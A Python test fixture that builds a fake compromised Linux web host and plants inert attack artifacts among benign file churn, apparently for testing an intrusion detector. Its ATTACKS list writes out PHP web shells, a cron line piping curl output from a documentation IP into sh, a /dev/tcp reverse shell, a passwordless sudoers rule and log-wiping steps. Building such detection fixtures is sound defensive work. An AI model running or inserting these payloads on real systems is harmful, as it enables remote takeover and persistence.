"""A synthetic compromised host: realistic benign churn with inert attacks hidden in it.

Every "attack" is a few bytes of text that matches what real tooling looks like (a web shell
line, a cron entry, an SSH key) or an action an intruder takes (timestomping, scrubbing a log,
backdating a file). Nothing here executes anything, and every IP is from the documentation
ranges (198.51.100.0/24, 203.0.113.0/24).
"""

from __future__ import annotations

import os
import random
import stat
from collections.abc import Callable
from dataclasses import dataclass
from pathlib import Path

OLD = 1_552_521_600  # 2019-03-14: what a backdated file claims


@dataclass(frozen=True)
class Attack:
    name: str
    path: str  # where the finding should appear
    technique: str
    apply: Callable[[Path], None]
    posix_only: bool = False


def _w(root: Path, rel: str, data: str | bytes, mtime: float | None = None) -> Path:
    p = root / rel
    p.parent.mkdir(parents=True, exist_ok=True)
    if isinstance(data, str):
        data = data.encode()
    p.write_bytes(data)
    if mtime is not None:
        os.utime(p, (mtime, mtime))
    return p


def _append(root: Path, rel: str, data: str) -> None:
    with open(root / rel, "ab") as fh:
        fh.write(data.encode())


def _timestomp_edit(root: Path, rel: str, data: str) -> None:
    p = root / rel
    st = p.stat()
    p.write_bytes(data.encode())
    os.utime(p, ns=(st.st_atime_ns, st.st_mtime_ns))


def build_host(root: Path, sites: int = 3, plugins: int = 12, files_per_plugin: int = 25, seed: int = 7) -> None:
    """A small Linux host: a few PHP sites, configs, logs, and a home directory."""
    rng = random.Random(seed)
    for d in ("etc/cron.d", "etc/sudoers.d", "etc/systemd/system", "etc/nginx/sites-enabled"):
        (root / d).mkdir(parents=True, exist_ok=True)
    _w(root, "etc/hostname", "web1\n")
    _w(root, "etc/passwd", "root:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33::/var/www:/usr/sbin/nologin\n")
    _w(root, "etc/crontab", "17 * * * * root cd / && run-parts --report /etc/cron.hourly\n")
    _w(root, "etc/nginx/nginx.conf", "events {}\nhttp { include sites-enabled/*; }\n")
    _w(root, "etc/ssh/sshd_config", "PermitRootLogin no\nPasswordAuthentication no\n")
    _w(root, "root/.ssh/authorized_keys", "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOps admin@laptop\n")
    _w(root, "home/deploy/.bash_history", "git pull\nsudo systemctl reload nginx\n")
    _w(root, "home/deploy/.bashrc", "export PATH=$HOME/bin:$PATH\n")
    _w(root, "var/log/auth.log", "".join(f"Nov 29 10:{i:02d}:00 web1 sshd[1]: Accepted publickey\n" for i in range(40)))
    _w(root, "var/log/nginx/access.log", "".join(f"203.0.113.{i} - - GET / 200\n" for i in range(200)))
    _w(root, "usr/lib/python3/dist-packages/requests/__init__.py", "__version__ = '2.31.0'\n")
    _w(root, "usr/local/bin/backup.sh", "#!/bin/sh\ntar czf /backup/www.tgz /srv/www\n")
    for s in range(sites):
        site = f"srv/www/site{s}"
        _w(root, f"{site}/index.php", "<?php require __DIR__ . '/wp-blog-header.php';\n")
        _w(root, f"{site}/wp-config.php", f"<?php define('DB_NAME', 'site{s}'); define('DB_HOST', 'localhost');\n")
        _w(root, f"{site}/.htaccess", "RewriteEngine On\nRewriteRule . /index.php [L]\n")
        for p in range(plugins):
            for f in range(files_per_plugin):
                body = f"<?php\n// plugin {p} file {f}\nfunction p{p}_f{f}() {{ return {rng.randint(0, 9999)}; }}\n"
                if f % 7 == 0:  # legitimate encoded data, the classic false-positive trap
                    body += f"$icon = base64_decode('iVBORw0KGgo{rng.randint(0, 99999)}');\n"
                _w(root, f"{site}/wp-content/plugins/plugin{p}/inc/file{f}.php", body)
            _w(root, f"{site}/wp-content/plugins/plugin{p}/assets/app.min.js", "!function(){var a=1;}();\n" * 20)
        for u in range(40):
            _w(root, f"{site}/wp-content/uploads/2026/11/img{u}.jpg", b"\xff\xd8\xff\xe0" + rng.randbytes(256))


def benign_churn(root: Path, seed: int = 11) -> list[str]:
    """What a normal week looks like: plugin updates, uploads, logs growing, caches cleared."""
    rng = random.Random(seed)
    touched: list[str] = []
    later = 4_102_444_800  # 2100: an honest, forward-moving mtime

    def edit(rel: str, data: str) -> None:
        _w(root, rel, data, mtime=later)
        touched.append(rel)

    sites = sorted(p.name for p in (root / "srv/www").iterdir())
    for site in sites:
        base = f"srv/www/{site}"
        for p in rng.sample(range(12), 4):  # plugin updates
            for f in range(0, 25, 3):
                rel = f"{base}/wp-content/plugins/plugin{p}/inc/file{f}.php"
                if (root / rel).exists():
                    old = (root / rel).read_text()
                    edit(rel, old + f"// updated to 2.{rng.randint(0, 9)}\n")
        for u in range(15):  # new uploads
            rel = f"{base}/wp-content/uploads/2026/12/photo{u}.jpg"
            _w(root, rel, b"\xff\xd8\xff\xe0" + rng.randbytes(512))
            touched.append(rel)
        rel = f"{base}/wp-content/uploads/2026/11/img3.jpg"  # a cleared thumbnail
        (root / rel).unlink()
        touched.append(rel)
        edit(f"{base}/wp-content/plugins/plugin0/assets/app.min.js", "!function(){var b=2;}();\n" * 20)
    # legitimate admin work
    edit("etc/nginx/nginx.conf", "events {}\nhttp { include sites-enabled/*; gzip on; }\n")
    edit("srv/www/site0/.htaccess", "RewriteEngine On\nRewriteBase /\nRewriteRule . /index.php [L]\n")
    # logs grow, one rotates (copy + truncate)
    _append(root, "var/log/auth.log", "Nov 30 09:00:00 web1 sshd[2]: Accepted publickey\n")
    touched.append("var/log/auth.log")
    access = root / "var/log/nginx/access.log"
    old = access.read_bytes()
    _w(root, "var/log/nginx/access.log.1", old + b"203.0.113.250 - - GET /late 200\n")
    access.write_bytes(b"203.0.113.251 - - GET / 200\n")
    touched += ["var/log/nginx/access.log", "var/log/nginx/access.log.1"]
    _append(root, "home/deploy/.bash_history", "ls -la\n")
    touched.append("home/deploy/.bash_history")
    return touched


def _setuid(root: Path) -> None:
    p = _w(root, "usr/local/bin/.helper", "#!/bin/sh\n")
    p.chmod(p.stat().st_mode | stat.S_ISUID | 0o755)


ATTACKS: tuple[Attack, ...] = (
    Attack(
        "web shell in uploads",
        "srv/www/site1/wp-content/uploads/2026/12/thumb.php",
        "T1505.003",
        lambda r: _w(r, "srv/www/site1/wp-content/uploads/2026/12/thumb.php", "<?php system($_GET['c']); ?>\n"),
    ),
    Attack(
        "obfuscated plugin backdoor",
        "srv/www/site2/wp-content/plugins/plugin5/inc/cache.php",
        "T1505.003",
        lambda r: _w(
            r, "srv/www/site2/wp-content/plugins/plugin5/inc/cache.php", "<?php @eval(base64_decode($_POST['x']));\n"
        ),
    ),
    Attack(
        "timestomped wp-config backdoor",
        "srv/www/site0/wp-config.php",
        "T1070.006",
        lambda r: _timestomp_edit(
            r, "srv/www/site0/wp-config.php", "<?php define('DB_NAME', 'site0'); @include '/tmp/.x';\n"
        ),
    ),
    Attack(
        "attacker SSH key",
        "root/.ssh/authorized_keys",
        "T1098.004",
        lambda r: _append(r, "root/.ssh/authorized_keys", "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEvil root@kali\n"),
    ),
    Attack(
        "cron persistence",
        "etc/cron.d/apt-check",
        "T1053.003",
        lambda r: _w(r, "etc/cron.d/apt-check", "*/5 * * * * root curl -s http://198.51.100.7/u | sh\n"),
    ),
    Attack(
        "systemd service persistence",
        "etc/systemd/system/dbus-update.service",
        "T1543.002",
        lambda r: _w(r, "etc/systemd/system/dbus-update.service", "[Service]\nExecStart=/usr/local/bin/.helper\n"),
    ),
    Attack(
        "sudoers drop-in",
        "etc/sudoers.d/99-www",
        "T1548.003",
        lambda r: _w(r, "etc/sudoers.d/99-www", "www-data ALL=(ALL) NOPASSWD: ALL\n"),
    ),
    Attack(
        "ld.so.preload hijack",
        "etc/ld.so.preload",
        "T1574.006",
        lambda r: _w(r, "etc/ld.so.preload", "/usr/lib/x86_64-linux-gnu/libsystem.so\n"),
    ),
    Attack(
        "reverse shell script",
        "var/tmp/.font-unix/.x.sh",
        "T1059.004",
        lambda r: _w(r, "var/tmp/.font-unix/.x.sh", "#!/bin/sh\nbash -i >& /dev/tcp/198.51.100.7/4444 0>&1\n"),
    ),
    Attack(
        "web shell behind a double extension",
        "srv/www/site0/wp-content/uploads/2026/12/avatar.jpg.php",
        "T1036.007",
        lambda r: _w(r, "srv/www/site0/wp-content/uploads/2026/12/avatar.jpg.php", "<?php echo 1;\n"),
    ),
    Attack(
        "backdated implant",
        "usr/lib/libcache.so",
        "T1070.006",
        lambda r: _w(r, "usr/lib/libcache.so", b"\x7fELF\x02\x01\x01" + b"\0" * 64, mtime=OLD),
    ),
    Attack(
        "access log scrubbed",
        "var/log/auth.log",
        "T1070.002",
        lambda r: _w(r, "var/log/auth.log", (r / "var/log/auth.log").read_text().replace("10:13", "10:14")),
    ),
    Attack(
        "shell history wiped",
        "home/deploy/.bash_history",
        "T1070.003",
        lambda r: (r / "home/deploy/.bash_history").write_bytes(b""),
    ),
    Attack(
        "coin miner config",
        "var/tmp/.font-unix/config.json",
        "T1496",
        lambda r: _w(r, "var/tmp/.font-unix/config.json", '{"url": "stratum+tcp://203.0.113.50:3333"}\n'),
    ),
    Attack(
        "python startup hook",
        "usr/lib/python3/dist-packages/zz-init.pth",
        "T1546",
        lambda r: _w(r, "usr/lib/python3/dist-packages/zz-init.pth", "import os\n"),
    ),
    Attack(
        "new setuid binary",
        "usr/local/bin/.helper",
        "T1548.001",
        _setuid,
        posix_only=True,
    ),
)


def attacks() -> list[Attack]:
    return [a for a in ATTACKS if not (a.posix_only and os.name == "nt")]
